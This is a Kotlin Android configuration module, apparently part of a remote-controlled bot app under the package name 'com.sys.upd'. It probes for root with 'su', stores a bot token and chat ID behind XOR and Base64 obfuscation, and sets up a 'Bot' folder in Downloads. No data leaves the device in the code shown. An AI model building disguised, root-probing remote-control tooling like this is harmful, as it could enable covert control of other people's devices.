package com.sys.upd

import android.content.Context
import android.os.Environment
import android.util.Base64
import java.io.File
import java.util.concurrent.TimeUnit

@Volatile private var rootCache: Boolean? = null

fun isRoot(): Boolean = rootCache ?: runCatching {
    ProcessBuilder("su", "-c", "id").start().waitFor(3, TimeUnit.SECONDS) == 0
}.getOrDefault(false).also { rootCache = it }

object Cfg {
    private const val K = 0x5A
    private fun p(c: Context) = c.getSharedPreferences("c", 0)
    private fun o(c: Context) = c.getSharedPreferences("o", 0)

    private fun enc(s: String) = Base64.encodeToString(
        ByteArray(s.length) { (s[it].code xor K).toByte() }, Base64.NO_WRAP)

    private fun dec(s: String): String = runCatching {
        String(Base64.decode(s, Base64.NO_WRAP).map { (it.toInt() xor K).toByte() }.toByteArray())
    }.getOrDefault("")

    fun token(c: Context): String {
        val saved = dec(p(c).getString("t", "") ?: "")
        if (saved.isNotEmpty()) return saved
        return if (Secret.TOKEN.length > 20) Secret.TOKEN else ""
    }

    fun chat(c: Context): Long {
        val v = p(c).getLong("i", 0L)
        return if (v != 0L) v else Secret.CHAT
    }

    fun ready(c: Context) = token(c).isNotEmpty() && chat(c) != 0L

    fun save(c: Context, t: String, i: Long) {
        p(c).edit().putString("t", enc(t)).putLong("i", i).commit()
    }

    fun offset(c: Context) = o(c).getLong("o", 0L)
    fun offset(c: Context, v: Long) { o(c).edit().putLong("o", v).apply() }

    @Suppress("DEPRECATION")
    fun dir(c: Context): File {
        val pub = File(Environment.getExternalStoragePublicDirectory(
            Environment.DIRECTORY_DOWNLOADS), "Bot")
        val ok = runCatching {
            pub.mkdirs()
            File(pub, ".probe").writeText("x")
            true
        }.getOrDefault(false)
        if (ok) return pub
        return File(c.getExternalFilesDir(null) ?: c.filesDir, "in").apply { mkdirs() }
    }
}
